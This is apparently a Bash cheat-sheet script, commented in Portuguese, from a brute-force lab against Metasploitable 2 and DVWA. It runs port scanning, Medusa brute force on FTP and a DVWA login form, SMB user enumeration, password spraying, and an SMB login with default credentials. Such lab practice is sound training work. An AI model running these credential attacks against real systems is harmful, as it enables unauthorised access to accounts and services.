#!/bin/bash
# ==============================================================
# Comandos utilizados no laboratório de força bruta
# Kali Linux + Medusa + Metasploitable 2 + DVWA
# Uso: referência / cola rápida. Ajuste os IPs ao seu ambiente.
# ==============================================================

ALVO="192.168.56.101"

echo "[1] Reconhecimento de portas e serviços"
nmap -sV -p- "$ALVO"

echo "[2] Forca bruta FTP"
medusa -h "$ALVO" -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f

echo "[3] Forca bruta em formulario web (DVWA)"
medusa -h "$ALVO" -U wordlists/usuarios.txt -P wordlists/senhas.txt -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" -T 4

echo "[4] Enumeracao de usuarios SMB"
enum4linux -U "$ALVO"
nmap --script smb-enum-users -p 445 "$ALVO"

echo "[5] Password spraying SMB"
medusa -h "$ALVO" -U wordlists/usuarios_smb.txt -p "msfadmin" -M smbnt -t 2

echo "[6] Validacao do acesso SMB encontrado"
smbclient -L //"$ALVO"/ -U msfadmin%msfadmin
